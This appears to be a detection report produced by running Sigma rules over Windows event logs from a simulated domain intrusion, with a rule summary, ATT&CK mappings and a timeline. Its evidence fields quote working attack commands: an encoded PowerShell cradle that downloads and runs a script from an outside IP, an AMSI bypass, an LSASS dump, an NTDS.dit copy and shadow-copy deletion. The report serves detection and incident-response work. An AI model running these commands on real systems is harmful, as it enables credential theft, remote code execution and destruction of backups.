# sigma-evtx report

| | |
|---|---|
| Events | 34 (34 in scope) |
| Hosts | DC01.corp.example, FS01.corp.example, WS01.corp.example |
| Time range | 2026-03-14 08:58:00Z to 2026-03-14 09:31:00Z |
| Rules loaded | 22 detection, 5 correlation, 1 filter |
| Hits | 19 from 19 rules |

| Level | Hits |
|---|---:|
| critical | 3 |
| high | 12 |
| medium | 4 |
| low | 0 |
| informational | 0 |

## Rules that matched

| Level | Rule | Hits | First seen | Hosts | ATT&CK |
|---|---|---:|---|---|---|
| critical | Password Spray Followed by a Successful Logon *(correlation)* | 1 | 2026-03-14 08:58:48Z | DC01.corp.example | T1110.003, T1078 |
| critical | LSASS Dump via comsvcs.dll MiniDump | 1 | 2026-03-14 09:15:00Z | WS01.corp.example | T1003.001 |
| critical | Shadow Copies Deleted | 1 | 2026-03-14 09:30:00Z | FS01.corp.example | T1490 |
| high | Password Spray From One Source *(correlation)* | 1 | 2026-03-14 08:58:00Z | DC01.corp.example | T1110.003 |
| high | Office Application Spawns a Shell | 1 | 2026-03-14 09:05:02Z | WS01.corp.example | T1566.001, T1204.002 |
| high | Encoded PowerShell Command Contains a Download Cradle | 1 | 2026-03-14 09:05:02Z | WS01.corp.example | T1059.001, T1105 |
| high | PowerShell Download Cradle in Script Block | 1 | 2026-03-14 09:05:03Z | WS01.corp.example | T1059.001, T1105 |
| high | AMSI Bypass Attempt in PowerShell Script Block | 1 | 2026-03-14 09:05:04Z | WS01.corp.example | T1562.001 |
| high | Run Key Points at a User-Writable or Script Path | 1 | 2026-03-14 09:07:00Z | WS01.corp.example | T1547.001 |
| high | Kerberoasting - RC4 Tickets for Many SPNs *(correlation)* | 1 | 2026-03-14 09:12:00Z | DC01.corp.example | T1558.003 |
| high | Suspicious Process Access to LSASS | 1 | 2026-03-14 09:15:01Z | WS01.corp.example | T1003.001 |
| high | Service Installed That Runs a Shell or Lives in a Writable Path | 1 | 2026-03-14 09:20:00Z | DC01.corp.example | T1569.002, T1543.003 |
| high | NTDS.dit Copy via ntdsutil IFM | 1 | 2026-03-14 09:22:00Z | DC01.corp.example | T1003.003 |
| high | New Account Added to a Privileged Group *(correlation)* | 1 | 2026-03-14 09:25:00Z | DC01.corp.example | T1136.002, T1098 |
| high | Security Audit Log Cleared | 1 | 2026-03-14 09:31:00Z | DC01.corp.example | T1070.001 |
| medium | PowerShell With Encoded Command | 1 | 2026-03-14 09:05:02Z | WS01.corp.example | T1059.001, T1027 |
| medium | DNS Query for Paste Site or Tunnelling Service | 1 | 2026-03-14 09:05:03Z | WS01.corp.example | T1102, T1572 |
| medium | PowerShell Connects to a Public IP Address | 1 | 2026-03-14 09:05:03Z | WS01.corp.example | T1071.001, T1059.001 |
| medium | Discovery Burst - Several Recon Commands in a Short Time *(correlation)* | 1 | 2026-03-14 09:10:00Z | WS01.corp.example | T1033, T1069.002, T1482 |

## ATT&CK techniques

| Technique | Hits | Rules |
|---|---:|---|
| [T1003.001](https://attack.mitre.org/techniques/T1003/001/) | 2 | LSASS Dump via comsvcs.dll MiniDump; Suspicious Process Access to LSASS |
| [T1003.003](https://attack.mitre.org/techniques/T1003/003/) | 1 | NTDS.dit Copy via ntdsutil IFM |
| [T1027](https://attack.mitre.org/techniques/T1027/) | 1 | PowerShell With Encoded Command |
| [T1033](https://attack.mitre.org/techniques/T1033/) | 1 | Discovery Burst - Several Recon Commands in a Short Time |
| [T1059.001](https://attack.mitre.org/techniques/T1059/001/) | 4 | Encoded PowerShell Command Contains a Download Cradle; PowerShell Connects to a Public IP Address; PowerShell Download Cradle in Script Block; PowerShell With Encoded Command |
| [T1069.002](https://attack.mitre.org/techniques/T1069/002/) | 1 | Discovery Burst - Several Recon Commands in a Short Time |
| [T1070.001](https://attack.mitre.org/techniques/T1070/001/) | 1 | Security Audit Log Cleared |
| [T1071.001](https://attack.mitre.org/techniques/T1071/001/) | 1 | PowerShell Connects to a Public IP Address |
| [T1078](https://attack.mitre.org/techniques/T1078/) | 1 | Password Spray Followed by a Successful Logon |
| [T1098](https://attack.mitre.org/techniques/T1098/) | 1 | New Account Added to a Privileged Group |
| [T1102](https://attack.mitre.org/techniques/T1102/) | 1 | DNS Query for Paste Site or Tunnelling Service |
| [T1105](https://attack.mitre.org/techniques/T1105/) | 2 | Encoded PowerShell Command Contains a Download Cradle; PowerShell Download Cradle in Script Block |
| [T1110.003](https://attack.mitre.org/techniques/T1110/003/) | 2 | Password Spray Followed by a Successful Logon; Password Spray From One Source |
| [T1136.002](https://attack.mitre.org/techniques/T1136/002/) | 1 | New Account Added to a Privileged Group |
| [T1204.002](https://attack.mitre.org/techniques/T1204/002/) | 1 | Office Application Spawns a Shell |
| [T1482](https://attack.mitre.org/techniques/T1482/) | 1 | Discovery Burst - Several Recon Commands in a Short Time |
| [T1490](https://attack.mitre.org/techniques/T1490/) | 1 | Shadow Copies Deleted |
| [T1543.003](https://attack.mitre.org/techniques/T1543/003/) | 1 | Service Installed That Runs a Shell or Lives in a Writable Path |
| [T1547.001](https://attack.mitre.org/techniques/T1547/001/) | 1 | Run Key Points at a User-Writable or Script Path |
| [T1558.003](https://attack.mitre.org/techniques/T1558/003/) | 1 | Kerberoasting - RC4 Tickets for Many SPNs |
| [T1562.001](https://attack.mitre.org/techniques/T1562/001/) | 1 | AMSI Bypass Attempt in PowerShell Script Block |
| [T1566.001](https://attack.mitre.org/techniques/T1566/001/) | 1 | Office Application Spawns a Shell |
| [T1569.002](https://attack.mitre.org/techniques/T1569/002/) | 1 | Service Installed That Runs a Shell or Lives in a Writable Path |
| [T1572](https://attack.mitre.org/techniques/T1572/) | 1 | DNS Query for Paste Site or Tunnelling Service |

## Timeline

### `HIGH` 2026-03-14 08:58:00Z to 08:58:48Z · Password Spray From One Source

**Host:** DC01.corp.example · **ATT&CK:** T1110.003 · **Correlation:** `value_count`, 9 distinct TargetUserName in 9 events within 48s (window 10m)

| Field | Value |
|---|---|
| IpAddress | `198.51.100.66` |

### `CRITICAL` 2026-03-14 08:58:48Z to 09:02:10Z · Password Spray Followed by a Successful Logon

**Host:** DC01.corp.example · **ATT&CK:** T1110.003, T1078 · **Correlation:** `temporal_ordered`, password_spray -> network_logon within 3m (window 30m)

| Field | Value |
|---|---|
| IpAddress | `198.51.100.66` |

### `HIGH` 2026-03-14 09:05:02Z · Office Application Spawns a Shell

**Host:** WS01.corp.example · **ATT&CK:** T1566.001, T1204.002 · **Event:** Microsoft-Windows-Sysmon/Operational 1 (record 2)

| Field | Value |
|---|---|
| ParentImage | `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE` |
| Image | `C:\Windows\System32\cmd.exe` |
| CommandLine | `cmd.exe /c powershell -nop -w hidden /enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADYANgAvAGEALgBwAHMAMQAnACkA` |
| User | `CORP\alice` |

### `HIGH` 2026-03-14 09:05:02Z · Encoded PowerShell Command Contains a Download Cradle

**Host:** WS01.corp.example · **ATT&CK:** T1059.001, T1105 · **Event:** Microsoft-Windows-Sysmon/Operational 1 (record 3)

| Field | Value |
|---|---|
| CommandLine | `powershell -nop -w hidden /enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADYANgAvAGEALgBwAHMAMQAnACkA` |
| ParentImage | `C:\Windows\System32\cmd.exe` |
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |

### `MEDIUM` 2026-03-14 09:05:02Z · PowerShell With Encoded Command

**Host:** WS01.corp.example · **ATT&CK:** T1059.001, T1027 · **Event:** Microsoft-Windows-Sysmon/Operational 1 (record 3)

| Field | Value |
|---|---|
| CommandLine | `powershell -nop -w hidden /enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADYANgAvAGEALgBwAHMAMQAnACkA` |
| ParentImage | `C:\Windows\System32\cmd.exe` |
| User | `CORP\alice` |
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| OriginalFileName | `PowerShell.EXE` |

### `HIGH` 2026-03-14 09:05:03Z · PowerShell Download Cradle in Script Block

**Host:** WS01.corp.example · **ATT&CK:** T1059.001, T1105 · **Event:** Microsoft-Windows-PowerShell/Operational 4104 (record 1)

| Field | Value |
|---|---|
| ScriptBlockText | `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.66/a.ps1')` |

### `MEDIUM` 2026-03-14 09:05:03Z · DNS Query for Paste Site or Tunnelling Service

**Host:** WS01.corp.example · **ATT&CK:** T1102, T1572 · **Event:** Microsoft-Windows-Sysmon/Operational 22 (record 4)

| Field | Value |
|---|---|
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| QueryName | `paste.ee` |

### `MEDIUM` 2026-03-14 09:05:03Z · PowerShell Connects to a Public IP Address

**Host:** WS01.corp.example · **ATT&CK:** T1071.001, T1059.001 · **Event:** Microsoft-Windows-Sysmon/Operational 3 (record 5)

| Field | Value |
|---|---|
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| DestinationIp | `198.51.100.66` |
| DestinationPort | `80` |
| Initiated | `true` |

### `HIGH` 2026-03-14 09:05:04Z · AMSI Bypass Attempt in PowerShell Script Block

**Host:** WS01.corp.example · **ATT&CK:** T1562.001 · **Event:** Microsoft-Windows-PowerShell/Operational 4104 (record 2)

| Field | Value |
|---|---|
| ScriptBlockText | `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)` |

### `HIGH` 2026-03-14 09:07:00Z · Run Key Points at a User-Writable or Script Path

**Host:** WS01.corp.example · **ATT&CK:** T1547.001 · **Event:** Microsoft-Windows-Sysmon/Operational 13 (record 6)

| Field | Value |
|---|---|
| TargetObject | `HKU\S-1-5-21-3623811015-3361044348-30300820-1104\Software\Microsoft\Windows\CurrentVersion\Run\OneDriveUpdate` |
| Details | `C:\Users\alice\AppData\Roaming\Microsoft\odu.exe` |
| Image | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |

### `MEDIUM` 2026-03-14 09:10:00Z to 09:11:30Z · Discovery Burst - Several Recon Commands in a Short Time

**Host:** WS01.corp.example · **ATT&CK:** T1033, T1069.002, T1482 · **Correlation:** `temporal`, 3 of 3 rules within 90s (window 5m)

| Field | Value |
|---|---|
| Computer | `WS01.corp.example` |
| User | `CORP\alice` |

### `HIGH` 2026-03-14 09:12:00Z to 09:12:03Z · Kerberoasting - RC4 Tickets for Many SPNs

**Host:** DC01.corp.example · **ATT&CK:** T1558.003 · **Correlation:** `value_count`, 4 distinct ServiceName in 4 events within 3s (window 5m)

| Field | Value |
|---|---|
| IpAddress | `::ffff:192.0.2.101` |

### `CRITICAL` 2026-03-14 09:15:00Z · LSASS Dump via comsvcs.dll MiniDump

**Host:** WS01.corp.example · **ATT&CK:** T1003.001 · **Event:** Microsoft-Windows-Sysmon/Operational 1 (record 10)

| Field | Value |
|---|---|
| CommandLine | `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\Public\lsass.dmp full` |
| User | `CORP\alice` |

### `HIGH` 2026-03-14 09:15:01Z · Suspicious Process Access to LSASS

**Host:** WS01.corp.example · **ATT&CK:** T1003.001 · **Event:** Microsoft-Windows-Sysmon/Operational 10 (record 11)

| Field | Value |
|---|---|
| SourceImage | `C:\Windows\System32\rundll32.exe` |
| GrantedAccess | `0x1fffff` |
| CallTrace | `C:\Windows\SYSTEM32\ntdll.dll+9d4c4\|C:\Windows\System32\KERNELBASE.dll+2c13e\|UNKNOWN` |
| TargetImage | `C:\Windows\system32\lsass.exe` |

### `HIGH` 2026-03-14 09:20:00Z · Service Installed That Runs a Shell or Lives in a Writable Path

**Host:** DC01.corp.example · **ATT&CK:** T1569.002, T1543.003 · **Event:** System 7045 (record 1)

| Field | Value |
|---|---|
| ServiceName | `BTOBTO` |
| ImagePath | `%COMSPEC% /Q /c echo cd ^> \\127.0.0.1\C$\__output 2^>^&1 > %TEMP%\execute.bat & %COMSPEC% /Q /c %TEMP%\execute.bat & del %TEMP%\execute.bat` |
| AccountName | `LocalSystem` |

### `HIGH` 2026-03-14 09:22:00Z · NTDS.dit Copy via ntdsutil IFM

**Host:** DC01.corp.example · **ATT&CK:** T1003.003 · **Event:** Security 4688 (record 16)

| Field | Value |
|---|---|
| CommandLine | `ntdsutil.exe "ac i ntds" "ifm" "create full C:\Windows\Temp\x" q q` |
| User | `CORP\svc_backup` |
| Image | `C:\Windows\System32\ntdsutil.exe` |

### `HIGH` 2026-03-14 09:25:00Z to 09:26:30Z · New Account Added to a Privileged Group

**Host:** DC01.corp.example · **ATT&CK:** T1136.002, T1098 · **Correlation:** `temporal_ordered`, user_created -> added_to_privileged_group within 90s (window 15m)

| Field | Value |
|---|---|
| account_sid | `S-1-5-21-3623811015-3361044348-30300820-1301` |

### `CRITICAL` 2026-03-14 09:30:00Z · Shadow Copies Deleted

**Host:** FS01.corp.example · **ATT&CK:** T1490 · **Event:** Microsoft-Windows-Sysmon/Operational 1 (record 1)

| Field | Value |
|---|---|
| CommandLine | `vssadmin.exe delete shadows /all /quiet` |
| User | `CORP\helpdesk2` |
| Image | `C:\Windows\System32\vssadmin.exe` |

### `HIGH` 2026-03-14 09:31:00Z · Security Audit Log Cleared

**Host:** DC01.corp.example · **ATT&CK:** T1070.001 · **Event:** Security 1102 (record 19)

| Field | Value |
|---|---|
| SubjectUserName | `helpdesk2` |

